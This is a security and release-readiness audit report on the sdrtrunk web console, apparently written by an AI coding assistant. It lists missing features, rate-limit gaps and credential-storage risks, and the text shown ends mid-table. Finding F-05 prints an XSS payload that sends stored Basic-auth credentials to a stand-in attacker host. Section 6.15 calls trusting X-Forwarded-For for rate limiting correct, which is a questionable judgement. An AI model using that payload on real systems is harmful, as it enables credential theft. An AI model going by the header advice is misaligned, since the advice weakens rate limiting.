# sdrtrunk Web Console — Audit Report

**Branch:** `feat/web-console`  
**Audit Date:** 2025-07-16  
**Auditor:** GitHub Copilot (source review)  
**Canonical Reference:** `WEB_PLATFORM_PLAN.md`  

---

## 1. Objective

This audit covers the full sdrtrunk web console implementation — browser layer, REST API, service facades, live transport, security, and persistence — against `WEB_PLATFORM_PLAN.md` as the binding specification.

**Questions the audit is expected to answer:**

1. Which plan features are implemented correctly, partially, or absent?
2. Are there security vulnerabilities that must be resolved before beta or production deployment?
3. Are there data-loss or reliability risks an operator would encounter in normal use?
4. Is the live transport (STOMP, binary WebSocket, chunked audio) wired correctly end-to-end?
5. What is the release risk rating, and what actions are required to reduce it?

**Audit type:** combined correctness + release-readiness + security.

Phases 1–6 are treated as the "implemented" target. Phase 7 (JWT, reverse-proxy, E2E) is in-scope for gap recording but out-of-scope for non-completion findings.

---

## 2. Scope

### In-Scope

| Layer | Coverage |
|---|---|
| Frontend routes | All 22 routes registered in `App.tsx` |
| REST controllers | All 17 controllers in `web/controller/` |
| Service facades | All 17 facades in `web/service/` |
| Bridge services | All 6 services in `web/bridge/` |
| Security | `BasicAuthSecurityConfig`, `MutationRateLimiter`, credential storage |
| Live transport | STOMP (`/ws/stomp`), binary WS (`/ws/spectrum`), chunked HTTP audio |
| Exception handling | `GlobalExceptionHandler`, `FxThreadHelper` timeout surface |
| Persistence | Playlist XML, preferences serialization, `sessionStorage` usage |
| Test infrastructure | All tests in `src/test/java/io/github/dsheirer/web/` |

### Out-of-Scope

- Native SDR hardware drivers (`source/tuner/`)
- DSP pipeline (`dsp/`)
- Protocol decoders (`module/decode/`)
- Audio codecs and JMBE native library internals (`audio/`)
- Desktop Swing/JavaFX GUI
- Phase 7 items (JWT auth, reverse-proxy base-path, E2E framework, keyboard shortcuts, theme)

### Environment

**Source review only.** No live server was available. All findings are derived from static analysis of source files, plan-vs-implementation comparison, and dependency/contract tracing. No manual UI testing, no API inspection via HTTP, no multi-session or long-running session validation was performed.

### Canonical Documents

- `WEB_PLATFORM_PLAN.md` — master feature and API contract reference
- `WEB_CONSOLE_AUDIT_PLAYBOOK.md` — audit structure requirement
- `dto-mapping.instructions.md`, `web-platform.instructions.md`, `testing.instructions.md`

---

## 3. System Inventory

### 3.1 Frontend Route Inventory

| Route | Component | Status vs. Plan |
|---|---|---|
| `/` | redirect → `/dashboard` | ✅ Present |
| `/dashboard` | `Dashboard` | ✅ Present |
| `/monitoring` | `NowPlaying` | ✅ Present |
| `/monitoring/events` | `EventTable` | ❌ **Missing** — route not registered, component not built |
| `/channels` | `ChannelList` | ✅ Present |
| `/channels/:id` | `ChannelDetail` | ✅ Present |
| `/tuners` | `TunerList` | ✅ Present |
| `/map` | `MapView` | ✅ Present |
| `/aliases` | `AliasList` | ✅ Present |
| `/aliases/:listName` | `AliasList` | ✅ Present |
| `/channel-maps` | `ChannelMaps` | ✅ Present |
| `/broadcasts` | `Broadcasts` | ✅ Present |
| `/playlists` | `PlaylistManager` | ✅ Present |
| `/icons` | `IconManager` | ✅ Present |
| `/integrations/radioreference` | `RadioReference` | ✅ Present |
| `/settings` | `Settings` | ✅ Present |
| `/settings/:section` | `Settings` | ✅ Present |
| `/spectrum` | `SpectrumView` | ✅ Present |
| `/spectrum/:tunerId` | `SpectrumView` | ✅ Present |
| `/diagnostics` | `Diagnostics` | ✅ Present |
| `/recordings` | `RecordingList` | ✅ Present |
| `/recordings/viewer` | `MessageRecordingViewer` | ✅ Present |
| `/login` | `Login` | ✅ Present |

**All routes lazy-loaded** via `React.lazy` + `Suspense`. No catch-all `*` → `NotFound` was verified but is expected given `react-router-dom` version.

### 3.2 Backend Controller Inventory

| Controller | Path Prefix | Rate-Limited | Status vs. Plan |
|---|---|---|---|
| `AliasController` | `/api/v1/aliases` | ✅ Yes | ✅ Present |
| `AudioController` | `/api/v1/audio` | N/A (reads only) | ✅ Present |
| `BroadcastController` | `/api/v1/broadcasts` | ❌ **No** | ✅ Present / **rate-limit gap** |
| `CalibrationController` | `/api/v1/calibration` | ✅ Yes | ✅ Present |
| `ChannelController` | `/api/v1/channels` | ❌ **No** | ✅ Present / **rate-limit gap** |
| `ChannelMapController` | `/api/v1/channel-maps` | ✅ Yes | ✅ Present |
| `DiagnosticsController` | `/api/v1/diagnostics` | N/A (reads + report gen) | ✅ Present |
| `IconController` | `/api/v1/icons` | ✅ Yes | ✅ Present |
| `IntegrationController` | `/api/v1/integrations` | ✅ Yes | ✅ Present |
| `JmbeController` | `/api/v1/jmbe` | ✅ Yes | ✅ Present |
| `MapController` | `/api/v1/map` | ✅ Yes (view persist) | ✅ Present |
| `PlaylistController` | `/api/v1/playlists` | ✅ Yes | ✅ Present |
| `PreferenceController` | `/api/v1/preferences` | ✅ Yes | ✅ Present |
| `RecordingController` | `/api/v1/recordings` | N/A (reads + decode) | ✅ Present |
| `SpectrumController` | `/api/v1/spectrum` | N/A (reads only) | ✅ Present |
| `SystemController` | `/api/v1/system` | Partial | ✅ Present / **resource endpoint missing** |
| `TunerController` | `/api/v1/tuners` | ✅ Yes | ✅ Present |
| `EventController` | `/api/v1/events` | — | ❌ **Missing** |

### 3.3 Service Facade Inventory

All 17 service facades in `web/service/` are present. The plan's `CallService` equivalent is handled inside `WebEventBridgeService`. `MessageRecordingService` is present as an extension not in the original plan table.

### 3.4 Bridge Service Inventory

| Service | STOMP/WS Output | Notes |
|---|---|---|
| `WebEventBridgeService` | `/topic/channels/state`, `/topic/events`, `/topic/events/{channelUuid}`, `/topic/calls`, `/topic/tuners/state`, `/topic/system/status`, `/topic/streams` | Does **not** publish `/topic/recordings` |
| `WebMapBridgeService` | `/topic/map/entities` | ✅ |
| `WebSignalBridgeService` | `/topic/channels/signal` | ✅ |
| `WebAudioService` | Binary WS (audio) via AudioController | Bounded queues (512 incoming, 200/consumer), 5 s keepalive, 30 s orphan audit |
| `WebSpectralService` | `/ws/spectrum?tunerId={id}` | Reference-counted per tuner |
| `WebLogBuffer` | REST-only buffer for `DiagnosticsController` | ✅ |

**Published by controller directly (not bridge):**
- `/topic/jmbe/status` — published inside `JmbeController` during install flow

**Plan-specified but absent:**
- `/topic/recordings` — not published anywhere in the codebase

### 3.5 Live Transport Summary

| Transport | Path | Frame / Protocol | Auth | Backpressure |
|---|---|---|---|---|
| STOMP / SockJS | `/ws/stomp` | JSON over STOMP 1.2 | Unauthenticated (by design, LAN) | None — STOMP is fire-and-forget |
| Spectrum binary WS | `/ws/spectrum?tunerId=` | int64 centerFreq, float32 sampleRate, uint16 binCount, float32[] bins | Unauthenticated | Reference-counted sessions |
| Chunked audio | `/api/v1/audio/stream/{channelUuid}` | MP3 chunks (chunked transfer) | HTTP Basic | 200-chunk bounded queue per consumer |
| Chunked audio (mix) | `/api/v1/audio/stream/all` | MP3 chunks | HTTP Basic | Same as above |

**Spectrum frame layout** confirmed to match `WEB_PLATFORM_PLAN.md` §Binary WebSocket. Frontend decodes `int64` center frequency via `BigInt`, correct for JavaScript.

**No STOMP heartbeat configured** on client (`heartbeatIncoming`/`heartbeatOutgoing` absent from `stompStore.ts`) or server. STOMP 1.2 default (`0,0`) disables heartbeat entirely.

### 3.6 Persistence Touchpoints

| Touchpoint | Location | Format | Upgrade Risk |
|---|---|---|---|
| Playlist + aliases + channels | `$SDRTRUNK_HOME/playlist.xml` | Jackson XML | Schema changes require migration |
| Global preferences | `$SDRTRUNK_HOME/sdrtrunk_preferences.xml` | Jackson XML | Same |
| Web server password | Inside preferences XML | bcrypt hash | Password must be reset if hash algo changes |
| Icon files | `$SDRTRUNK_HOME/icons/` | PNG/image files | None |
| Auth credentials (browser) | `sessionStorage['sdrtrunk.web.basic-auth']` | base64 `user:pass` | Cleared on tab close |

---

## 4. Audit Method

The audit was performed entirely by static source analysis. The following methods were applied across all in-scope artefacts:

1. **Full file reads** — all 17 controllers, all 6 bridge services, all key service facades (`AliasService`, `ChannelService`, `WebEventBridgeService`, `WebAudioService`, `WebSpectralService`), all 19 frontend page components, all 4 hooks, all 4 Zustand stores, all of `api/client.ts` (~850 lines).

2. **Plan-vs-implementation comparison** — every route, controller, STOMP topic, binary WS path, DTO shape, and API contract in `WEB_PLATFORM_PLAN.md` was cross-referenced against the actual implementation.

3. **Security static analysis** — `BasicAuthSecurityConfig`, `MutationRateLimiter`, `WebConfiguration.addCorsMappings`, `BinaryWebSocketConfiguration`, `GlobalExceptionHandler`, `authStore.ts` (credential storage), `/ws/**` auth exemption, CSP absence, open-redirect guard in `routing.ts`.

4. **Thread-model analysis** — `FxThreadHelper.runOnFxThread()` timeout behavior, `GlobalExceptionHandler` exception-to-status mapping, bridge service `Platform.runLater()` dispatch patterns.

5. **Test coverage inventory** — all test files in `src/test/java/io/github/dsheirer/web/controller/` enumerated; gaps against controller inventory documented.

6. **OpenAPI contract review** — `web/specs/openapi.json` existence verified; `npm run generate-api` script present in `package.json` but hand-maintained `client.ts` is the actual source of truth.

**Evidence not collected (limitations):**
- No live server startup or HTTP API responses
- No browser session testing (STOMP reconnect, auth token expiry, tab duplication)
- No long-running session or multi-tab concurrency testing
- No load or rate-limit stress testing

---

## 5. Findings

Findings are ordered by severity (Critical → High → Medium → Low → Info).

---

### F-01 — No React ErrorBoundary
**Severity:** Critical  
**Category:** Bug / Design gap  
**Regression risk:** High  
**Security dimension:** No

**Problem:** No `ErrorBoundary` component exists in the codebase. No error boundary wraps route components in `App.tsx` or `AppShell`. React 19 does not automatically recover from render errors; an uncaught exception in any page component renders a blank white screen for the entire application.

**Impact:** Complete UI loss for an SDR operator. The only recovery path is a full page reload, which discards any unsaved work. For an embedded LAN tool controlling live SDR hardware, this is a blocking operational risk.

**Reproduction path:** Any runtime exception thrown inside a page's `render` / `return` — for example, accessing a property of an undefined `DTO` shape returned by a 404, or a STOMP message arriving with an unexpected shape — will crash the entire app.

**Root cause:** Component specified in plan (`components/common/ErrorBoundary.tsx`) was never implemented.

**Workaround:** None. Full page reload required.

---

### F-02 — No Dirty-Form Protection
**Severity:** Critical  
**Category:** Design gap / Data-loss risk  
**Regression risk:** Medium  
**Security dimension:** No

**Problem:** No `useBlocker` hook, no `window.beforeunload` listener, and no navigation guard exists anywhere in the frontend codebase. Any in-progress edit — channel configuration, alias entry, broadcast setup, preference change — is silently discarded when the user navigates away.

**Impact:** Data loss on any unsaved form. An operator editing a complex P25 channel configuration who accidentally clicks the sidebar navigates away with no warning and loses all changes.

**Reproduction path:** Open `ChannelDetail`, edit the channel name, click any sidebar item. Changes are discarded silently.

**Root cause:** Never implemented. React Router v7's `useBlocker` API is the correct mechanism.

**Workaround:** None.

---

### F-03 — `ChannelController` Mutations Lack Rate Limiting
**Severity:** High  
**Category:** Security gap  
**Regression risk:** Low  
**Security dimension:** Yes

**Problem:** `ChannelController` does not inject or use `MutationRateLimiter`. All mutation endpoints (`POST /channels`, `PUT /channels/{id}`, `DELETE /channels/{id}`, `POST /channels/{id}/start`, `POST /channels/{id}/stop`) are unprotected by per-IP rate limiting.

**Impact:** A LAN-accessible actor (or rogue browser context) can flood channel start/stop operations. Channel start/stop goes through `FxThreadHelper.runOnFxThread()` with a 5-second JavaFX-thread lock per request. A flood of start/stop requests will saturate the FX thread and starve the desktop GUI.

**Reproduction path:** Loop `POST /api/v1/channels/{id}/start` at maximum concurrency from any LAN client.

**Root cause:** Oversight. All other mutation-heavy controllers (`AliasController`, `TunerController`, `IntegrationController`, etc.) correctly inject `MutationRateLimiter` via `@Autowired`.

**Workaround:** None (firewall the API port on untrusted segments).

---

### F-04 — `BroadcastController` Mutations Lack Rate Limiting
**Severity:** High  
**Category:** Security gap  
**Regression risk:** Low  
**Security dimension:** Yes

**Problem:** `BroadcastController` does not inject or use `MutationRateLimiter`. All mutation endpoints (`POST /broadcasts`, `PUT /broadcasts/{id}`, `DELETE /broadcasts/{id}`, `POST /broadcasts/{id}/alias-lists/{name}`, `DELETE /broadcasts/{id}/alias-lists/{name}`) are unprotected.

**Impact:** Same FX-thread saturation risk as F-03. Broadcast mutations also involve network streaming state changes that compound the DoS surface.

**Root cause:** Oversight, same pattern as F-03.

**Workaround:** None.

---

### F-05 — Auth Credentials Stored in `sessionStorage`
**Severity:** High  
**Category:** Security issue  
**Regression risk:** Low  
**Security dimension:** Yes

**Problem:** `authStore.ts` persists the base64-encoded `user:pass` string under the key `sdrtrunk.web.basic-auth` in `window.sessionStorage`. `WEB_PLATFORM_PLAN.md` is explicit: credentials must be stored "in memory only (module-level variable) — never localStorage or sessionStorage."

`sessionStorage` survives across the tab's full lifetime and can be read by any JavaScript executing in the same origin — including injected scripts if an XSS vulnerability is present. Beacon-based XSS extraction of `sessionStorage` is a well-known exfiltration path (OWASP A7).

**Impact:** If any stored XSS (e.g., via user-controlled alias names, talkgroup labels, or channel names rendered into the DOM without sanitisation) is ever introduced, the stored credential is immediately exfiltrated. Even a reflected XSS in a diagnostic log entry would be sufficient.

**Reproduction path (theoretical):** Inject `<img onerror="fetch('https://attacker/'+btoa(sessionStorage.getItem('sdrtrunk.web.basic-auth')))" src=x>` into any user-controlled field that is rendered as inner HTML.

**Root cause:** Developer convenience — `sessionStorage` prevents the re-login prompt on page refresh. The correct fix is to store credentials in a module-level closure variable (lost on refresh, user re-prompts) or use the `Credentials Management API`.

**Workaround:** Log out after each session; do not leave authenticated tabs open on shared machines.

---

### F-06 — No Content-Security-Policy Headers
**Severity:** High  
**Category:** Security gap  
**Regression risk:** Low  
**Security dimension:** Yes

**Problem:** No CSP headers are set anywhere in the application. Neither `BasicAuthSecurityConfig` nor `WebConfiguration` nor any Tomcat connector configuration adds a `Content-Security-Policy` response header.

**Impact:** Without CSP, any injected content (via XSS, injected script tags, or `javascript:` URIs) executes without browser restriction. CSP is the primary browser enforcement layer for XSS mitigation and is explicitly required by the audit playbook.

**Root cause:** Never configured.

**Recommended minimum policy:**
```
default-src 'self'; connect-src 'self' ws://localhost:* wss://localhost:*; img-src 'self' data: blob:; script-src 'self'; style-src 'self' 'unsafe-inline'; font-src 'self';
```
Note: `'unsafe-inline'` in `style-src` may be required by Tailwind CSS until nonce-based inline styles are threaded through the build.

---

### F-07 — `/topic/recordings` STOMP Topic Is Dark
**Severity:** Medium  
**Category:** Feature gap / Design gap  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `WEB_PLATFORM_PLAN.md` specifies a `/topic/recordings` STOMP topic that the backend publishes when a new recording is completed, and the frontend subscribes to for real-time updates. Neither exists:

- `WebEventBridgeService` does not publish to `/topic/recordings`
- No bridge service or controller publishes to this topic
- `RecordingList.tsx` has no STOMP subscription; it polls `recordingsApi.getAll()` every 15 seconds

**Impact:** A newly completed recording takes up to 15 seconds to appear in the recordings list. In a busy trunked system with high call volume, the list will frequently appear stale.

**Root cause:** The recording-completion event hook in the backend was never bridged to a STOMP publisher.

---

### F-08 — `EventController` and `EventTable` Not Built
**Severity:** Medium  
**Category:** Feature gap  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** The plan specifies:
- `EventController` at `/api/v1/events` — `GET /events` with query filters (channel, type, date range)
- `/monitoring/events` route in `App.tsx`
- `EventTable` page component

None of these exist. `eventController.java` is absent from `web/controller/`. The `/monitoring/events` route is not registered in `App.tsx`. No `EventTable` page exists in `web/src/pages/`.

The `/monitoring` route currently shows `NowPlaying` only. The monitoring section of the application is incomplete.

**Impact:** Operators have no way to query historical events by filter. They must resort to the raw per-channel event list in `ChannelDetail`.

---

### F-09 — `GET /system/resources` Endpoint Missing
**Severity:** Medium  
**Category:** Feature gap / Contract gap  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `WEB_PLATFORM_PLAN.md` specifies `GET /system/resources` (JVM heap, thread counts, CPU load). `SystemController` implements `GET /status` and `GET /info` but has no `/resources` mapping. `client.ts` has no `systemApi.getResources()` method.

**Impact:** If any UI component or external consumer depends on this endpoint, it receives a 404. The `Diagnostics` page currently polls `GET /system/status` for metrics — the absence of `/resources` limits the diagnostic surface.

---

### F-10 — No STOMP Heartbeat Configured
**Severity:** Medium  
**Category:** Operational / Reliability risk  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `stompStore.ts` does not set `heartbeatIncoming` or `heartbeatOutgoing`. STOMP 1.2 default is `0,0` (heartbeat disabled). The Spring STOMP configuration also does not advertise server heartbeat.

**Impact:** In any deployment behind an nginx reverse-proxy, HAProxy, or cloud load-balancer with a TCP idle timeout (commonly 60–300 seconds), idle STOMP connections will be silently terminated by the intermediary. The frontend's 5-second reconnect will recover, but there is a window of message loss (typically one STOMP frame per topic per reconnect window) that cannot be recovered because STOMP has no replay semantics. For a busy system this is not observable, but for an idle monitoring session (e.g., overnight logging) it breaks real-time alerting.

**Recommended fix:** Add `heartbeatIncoming: 10_000, heartbeatOutgoing: 10_000` to the `Client` constructor in `stompStore.ts` and enable `setMessageBroker().setHeartbeatValue(10_000, 10_000)` in the Spring STOMP config.

---

### F-11 — TypeScript API Client Is Fully Hand-Maintained
**Severity:** Medium  
**Category:** Structural / Drift risk  
**Regression risk:** High  
**Security dimension:** No

**Problem:** `WEB_PLATFORM_PLAN.md` specifies auto-generating the TypeScript client from the OpenAPI spec via `openapi-typescript-codegen`. `npm run generate-api` exists in `package.json` and `openapi-ts.config.ts` is present. However, `web/src/api/client.ts` (~850 lines of hand-written types and API helpers) is the actual source of truth used by all components.

`web/specs/openapi.json` exists but it is not clear whether it is kept current with the backend.

**Impact:** Every new or changed backend endpoint requires manual updates to three places: controller, DTO, and `client.ts`. Several concrete drifts are already present (see F-12 through F-14). Drift will silently compound as Phase 6–7 work continues.

**Recommendation:** Run `npm run generate-api` after every backend change as part of the build process, or integrate it into the Gradle `processResources` task via `exec`.

---

### F-12 — `calibrationApi.getStatus()` Path Diverges from Plan
**Severity:** Low  
**Category:** Contract gap  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `client.ts` calls `GET /api/v1/calibration/status`. Plan specifies `GET /api/v1/calibration`. `CalibrationController` must be the tie-breaker. If `CalibrationController` uses `@GetMapping("/status")` as a sub-path under `@RequestMapping("/api/v1/calibration")`, then both client and controller agree on the path but the plan is wrong. If the controller uses `@GetMapping` (root), the client is wrong. Whichever source is authoritative, the plan-vs-client-vs-controller triangle needs reconciliation before the OpenAPI spec can be treated as canonical.

---

### F-13 — Diagnostics Report Downloads Use POST Instead of GET
**Severity:** Low  
**Category:** Contract gap / REST convention  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `diagnosticsApi.downloadProcessingReport()` calls `POST /api/v1/diagnostics/reports/processing`; `diagnosticsApi.downloadThreadDump()` calls `POST /api/v1/diagnostics/reports/thread-dump`. Plan specifies `GET /diagnostics/reports/processing` and `GET /diagnostics/reports/threads`.

Using POST for a pure data-retrieval operation violates REST semantics, prevents browser-native file download (via `<a href>` or `window.location`), and bypasses HTTP caching. The current implementation works (the client constructs a `Blob` from the response), but the method deviation creates inconsistency in the API surface.

---

### F-14 — `FxThreadHelper` Timeout Surfaces as Untyped 500
**Severity:** Low  
**Category:** Reliability / Error contract  
**Regression risk:** Low  
**Security dimension:** No

**Problem:** `FxThreadHelper.runOnFxThread()` throws `new RuntimeException("Timed out waiting for FX thread dispatch")` on 5-second FX-thread timeout. `GlobalExceptionHandler` has no `@ExceptionHandler(RuntimeException.class)` mapping for this case. Spring Boot's default error handler will produce an opaque HTTP 500.

Plan specifies a `FxThreadTimeoutException → 503 Service Unavailable` mapping. That exception class does not exist. The 503 mapping does not exist in `GlobalExceptionHandler`.

**Impact:** Clients cannot distinguish a 503 (retryable, FX thread overloaded) from any other 500. The browser cannot apply backoff or retry-after semantics. In a scenario where F-03 or F-04 rate-limit flooding is occurring, the 503 signal would be operationally valuable.

**Fix:** Create `FxThreadTimeoutException extends RuntimeException`; make `FxThreadHelper` throw it; add `@ExceptionHandler(FxThreadTimeoutException.class) → 503 ProblemDetail` to `GlobalExceptionHandler`.

---

### F-15 — `GET /jmbe/releases/latest` Is Undocumented
**Severity:** Info  
**Category:** Documentation gap  
**Regression risk:** None  
**Security dimension:** No

**Problem:** `jmbeApi.getLatestRelease()` in `client.ts` calls `GET /api/v1/jmbe/releases/latest`. This endpoint does not appear in the plan's controller table. It is implemented and functional (verified by the JMBE Settings section which uses it), but it is absent from `web/specs/openapi.json`'s operation list (if not auto-generated).

**Fix:** Ensure the endpoint has an `@Operation` annotation and appears in the generated OpenAPI spec.

---

### F-16 — Plan-Specified Hook Files Not Present
**Severity:** Info  
**Category:** Refactor gap  
**Regression risk:** None  
**Security dimension:** No

**Problem:** Plan specifies `useLiveEvents.ts`, `useChannelState.ts`, `useSystemStatus.ts`, `useSpectralData.ts` as standalone reusable hooks in `web/src/hooks/`. Their logic is inlined directly in page components (`Dashboard`, `NowPlaying`, `ChannelDetail`, `SpectrumView`).

**Impact:** No functional regression. However, inline subscription logic is harder to unit-test and leads to duplication (both `Dashboard` and `NowPlaying` subscribe to `/topic/channels/state` with independent `useStompSubscription` calls).

---

### F-17 — Phase 7 Entirely Unimplemented
**Severity:** Info (Planned future work)  
**Category:** Planned / Not yet due  
**Regression risk:** None  
**Security dimension:** Partial (JWT)

**Items not yet started:**
- JWT auth (`AuthController`, refresh tokens, token storage)
- Reverse-proxy base-path support (`server.servlet.context-path` configuration)
- Browser notifications API integration
- Keyboard shortcut registry
- Theme toggle (dark/light)
- Full responsive design pass (mobile/tablet breakpoints)
- E2E test suite (Playwright or Cypress)

None of these are regressions — they are explicitly unchecked Phase 7 checkboxes. However, the absence of JWT auth means the Phase 7 security hardening (F-05 credential storage, F-06 CSP) cannot be fully resolved until Phase 7 is underway.

---

## 6. Surface-by-Surface Assessment

### 6.1 Authentication and Authorization

**What it does:**  
HTTP Basic auth enforced by `BasicAuthSecurityConfig`. Credentials stored as a bcrypt hash in `WebServerPreference`. `AuthenticationEntryPoint` returns RFC 9457 `ProblemDetail` on 401 (no `WWW-Authenticate` redirect). All `/ws/**` paths are explicitly unauthenticated — a documented design decision for LAN use.

**Correct:**  
- Bcrypt hashing with `BCryptPasswordEncoder` is properly applied
- Stateless session policy (`STATELESS`) prevents server-side session fixation
- CSRF disabled — appropriate for a stateless API
- Open-redirect guard in `routing.ts` (`sanitizeRedirectPath`) correctly rejects `//`-prefixed, `\`-containing, and external paths
- On `401`, authStore clears credentials and redirects to `/login`

**Incomplete / Incorrect:**
- Credentials stored in `sessionStorage` (see F-05)
- No CSP (see F-06)
- No rate limiting on login endpoint (no `LoginController` limiting basic-auth attempts)
- `/ws/**` unauthenticated: while documented, a compromised LAN host can directly subscribe to all STOMP topics with no auth challenge at all

**Risk:** High before Phase 7 JWT work hardens this surface.

---

### 6.2 Dashboard

**What it does:**  
STOMP subscriptions to `/topic/system/status`, `/topic/events`, `/topic/channels/state`. Seeds from `systemApi.getStatus()` and `channelsApi.getAll()` on mount.

**Correct:** Subscription wiring matches plan. REST seed queries prevent empty state on load. Loading and error states rendered.

**Incomplete / Incorrect:**
- No `ErrorBoundary` (see F-01) — a malformed STOMP frame processed by a reducer will crash the dashboard
- Inline STOMP subscription logic (see F-16) — duplicated with `NowPlaying`

---

### 6.3 NowPlaying (Monitoring)

**What it does:**  
Real-time call feed. Subscribes to `/topic/calls`, `/topic/channels/state`, `/topic/events`. Deferred filter support for channel/talkgroup focus.

**Correct:** Subscription topics match plan. Call card rendering correct.

**Incomplete / Incorrect:**
- `/monitoring/events` sub-route and `EventTable` absent (see F-08)
- No dirty-form protection for any filter settings (minor, as these are session state only)

---

### 6.4 Channel Management

**What it does:**  
`ChannelList` + `ChannelDetail`. Full CRUD via `channelsApi`. Channel start/stop. Per-channel STOMP subscriptions to `/topic/events/{channelUuid}` and `/topic/channels/signal`.

**Correct:**
- Per-channel event history seeded from `GET /api/v1/channels/{id}/events`
- Signal quality panel subscribes correctly to `/topic/channels/signal`
- Dual-path routing (`/channels/{id}` for numeric ID, `/channels/uuid/{uuid}` for UUID) works as implemented even though it deviates from the plan table

**Incomplete / Incorrect:**
- No dirty-form protection on channel editing (see F-02)
- `ChannelController` not rate-limited (see F-03)
- No ErrorBoundary (see F-01)

---

### 6.5 Tuner Management

**What it does:**  
`TunerList`. Full tuner display, hardware gain/correction controls, enable/disable, frequency override, spectrum launch. Subscribes to `/topic/tuners/state`.

**Correct:** STOMP subscription wiring correct. REST calls match controller. Hardware-specific controls (LNA, IF, mixer, BGT, AGC) rendered conditionally via `hasHardwareControls()`.

**Incomplete / Incorrect:**
- `tunersApi.setFrequency` uses `PUT /tuners/frequency` (body-based) rather than `PUT /tuners/{id}/frequency` path-based form specified in plan. Both variants exist in `TunerController`, making this a documentation inconsistency rather than a functional bug.

---

### 6.6 Spectrum View

**What it does:**  
`SpectrumView` opens a binary WebSocket to `/ws/spectrum?tunerId={id}`. Custom binary frame decoder reads int64 center frequency (via `BigInt`), float32 sample rate, uint16 bin count, float32[] bins. Rendered on `<canvas>` with reconnect backoff.

**Correct:** Frame decode matches `WebSpectralService` frame layout exactly. `BigInt` used for int64 — DataView endianness handled correctly. Reconnect backoff implemented. `CaptureViewButton` produces PNG snapshot via `html-to-image`.

**Incomplete / Incorrect:**
- No fallback when `BigInt` is unavailable (very old browsers)
- Spectrum canvas tab will crash the full app if `useSpectrumStream` throws during render (no ErrorBoundary — F-01)

---

### 6.7 Audio Streaming

**What it does:**  
`AudioPlayer` with `MediaSource` + `useAudioStream`. Chunked MP3 from `/api/v1/audio/stream/{channelUuid}` or `/api/v1/audio/stream/all`. Auth header injected manually.

**Correct:** 200-chunk bounded queue in `WebAudioService` prevents unbounded memory growth. 5-second silent keepalive prevents MP3 stream parser stall. Orphan audit at 30s clears disconnected consumers.

**Incomplete / Incorrect:**
- Phase 4 verification items (mConsumerCount tracking test, virtual cable test) remain unchecked in the plan
- Audio stream inherits the `sessionStorage` credential risk (F-05): the Basic auth value read from `sessionStorage` is injected as the `Authorization` request header

---

### 6.8 Alias Management

**What it does:**  
`AliasList` + `aliases/:listName`. Full CRUD for alias lists and individual aliases. Priority, color, identifier assignment, action assignment.

**Correct:** Rate-limited mutations. Plan-specified DTO shapes match implementation.

**Incomplete / Incorrect:**
- No dirty-form protection (see F-02)
- User-controlled alias name and identifier fields rendered in UI — these are potential XSS injection points if not sanitised. React JSX escapes by default so this is low risk, but the absence of CSP (F-06) removes the safety net.

---

### 6.9 Broadcast Management

**What it does:**  
Full CRUD for broadcast channels and their alias-list assignments.

**Correct:** Functional implementation present.

**Incomplete / Incorrect:**
- No `MutationRateLimiter` (see F-04)
- No dirty-form protection (see F-02)

---

### 6.10 Map View

**What it does:**  
Leaflet map displaying geo-tagged events. STOMP subscription to `/topic/map/entities`. REST seed from `GET /api/v1/map/entities`. Default view persisted via `PUT /api/v1/map/view`.

**Correct:** STOMP wiring correct. Initial REST load correct. View persistence correct.

**Incomplete / Incorrect:**
- Map tile provider is OpenStreetMap (`tile.openstreetmap.org`) — external network request from a LAN-deployed tool. The CSP (F-06) will need to explicitly allow this origin once added.
- No offline tile fallback.

---

### 6.11 Diagnostics

**What it does:**  
Polls `GET /system/status` every 5 seconds. Downloads processing report and thread dump via POST. Log viewer reads `WebLogBuffer` via REST.

**Correct:** Log ring buffer in `WebLogBuffer` prevents unbounded memory growth.

**Incomplete / Incorrect:**
- No live STOMP subscription — all metrics are REST-polled. A 5-second poll interval is acceptable but creates visual lag compared to STOMP push.
- Diagnostics report download uses `POST` (see F-13)
- `GET /system/resources` endpoint missing (see F-09) — JVM heap metrics will never be available until this is added

---

### 6.12 Recording Management

**What it does:**  
`RecordingList` polls every 15 seconds. `MessageRecordingViewer` accepts `.bits` file uploads and decodes via `POST /api/v1/recordings/decode`.

**Correct:** `.bits` file type validation in `MessageRecordingViewer` prevents invalid uploads. Stable key generation for decoded messages avoids React reconciliation issues with duplicate rows.

**Incomplete / Incorrect:**
- No STOMP subscription to `/topic/recordings` (see F-07) — 15-second polling is the only update mechanism
- Phase 6 verification item (recording/report/JMBE E2E test) remains unchecked

---

### 6.13 Settings

**What it does:**  
12 settings sections: application, web, directories, display, calls, recording, mp3, tuners, audio, talkgroups, jmbe, calibration. Backed by `preferencesApi.get/update`, `jmbeApi`, and `calibrationApi`.

**Correct:** JMBE install section uses STOMP `/topic/jmbe/status` for live progress. Calibration section uses STOMP subscription for live calibration progress. All 12 sections accounted for.

**Incomplete / Incorrect:**
- No dirty-form protection across all 12 sections (see F-02) — especially risky for the `web` section (password changes) and the audio routing section
- `calibrationApi.getStatus()` path deviation (see F-12)

---

### 6.14 Radio Reference Integration

**What it does:**  
`RadioReference.tsx` — login, browse systems/sites/channels by state/county, and import talkgroup/channel data directly into the playlist.

**Correct:** Full CRUD import flow present. Error handling for failed login and API errors present.

**Incomplete / Incorrect:**
- RadioReference credentials are entered in-page and passed directly to `IntegrationController`. No evidence these are persisted as plaintex (they flow through `IntegrationService` to the RR API and are not stored by sdrtrunk). This is correct behavior.

---

### 6.15 Rate Limiting

**What it does:**  
`MutationRateLimiter` uses a Guava `LoadingCache` of `RateLimiter` instances keyed by client IP (via `X-Forwarded-For` then `getRemoteAddr()`). 30-minute expiry, 10,000 max entries. RPS read from `WebServerPreference`.

**Correct:** Implementation is sound. IP extraction correctly prefers the `X-Forwarded-For` header for reverse-proxy deployments.

**Incorrect:**
- `ChannelController` and `BroadcastController` do not use it (see F-03, F-04)
- No rate limiting on `POST /recordings/decode` (file upload endpoint) — a large `.bits` file decodes synchronously on the request thread using the JMBE codec. This endpoint is a CPU-exhaustion vector.

---

### 6.16 Exception Handling

**What it does:**  
`GlobalExceptionHandler` maps typed exceptions to RFC 9457 `ProblemDetail` responses:

| Exception | HTTP Status |
|---|---|
| `BadRequestException` | 400 |
| `NoSuchElementException` | 404 |
| `NoResourceFoundException` | 404 |
| `IllegalArgumentException` | 422 |
